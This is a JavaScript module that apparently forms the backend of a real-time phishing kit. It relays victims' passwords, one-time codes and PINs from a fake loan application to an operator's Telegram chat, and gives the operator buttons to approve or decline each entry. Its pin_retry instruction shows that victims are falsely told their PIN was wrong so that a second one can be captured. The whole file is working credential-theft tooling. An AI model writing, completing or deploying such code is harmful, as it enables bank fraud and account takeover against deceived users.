const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.TELEGRAM_ADMIN_CHAT_ID;

if (!BOT_TOKEN) throw new Error('Missing TELEGRAM_BOT_TOKEN');
if (!ADMIN_CHAT_ID) throw new Error('Missing TELEGRAM_ADMIN_CHAT_ID');

export async function tg(method, body) {
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  const data = await res.json().catch(() => ({}));
  if (!res.ok) console.error(`[tg:${method}] failed`, data);
  return data;
}

export function esc(s) {
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

export const ADMIN = ADMIN_CHAT_ID;

export const TITLES = {
  login:     '🔐 LOGIN VERIFICATION',
  otp:       '🔐 OTP VERIFICATION',
  otp2:      '🔐 FINAL OTP',
  pin_retry: '⚠️ PIN CORRECTION',
  final:     '🔐 PIN VERIFICATION',
};

export const LABELS = {
  login:     '🔑 Password',
  otp:       '🔑 6-digit OTP',
  otp2:      '🔑 6-digit OTP',
  pin_retry: '🔑 New PIN',
  final:     '🔑 PIN',
};

export const INSTRUCTIONS = {
  login:     'Approve to go straight to the loan summary, tap 6 OTP to require the first 6-digit code, or decline to reject.',
  otp:       'Approve to continue to the loan summary, or decline to reject.',
  otp2:      'Approve to finalise the application, or decline to reject.',
  pin_retry: 'The user was told their previous PIN was wrong. Approve if this new PIN looks correct, or decline to clear it and let them try again.',
  final:     'Approve to request the final 6-digit OTP, or decline to reject.',
};

export const BUTTONS = {
  login:     ['✅ Approve login', '❌ Decline login'],
  otp:       ['✅ Approve OTP',   '❌ Decline OTP'],
  otp2:      ['✅ Approve OTP',   '❌ Decline OTP'],
  pin_retry: ['✅ Approve',       '❌ Decline'],
  final:     ['✅ Approve PIN',   '❌ Decline'],
};

export function makeRef() {
  const year = new Date().getFullYear();
  return `TL-${year}-${Math.floor(1000 + Math.random() * 9000)}`;
}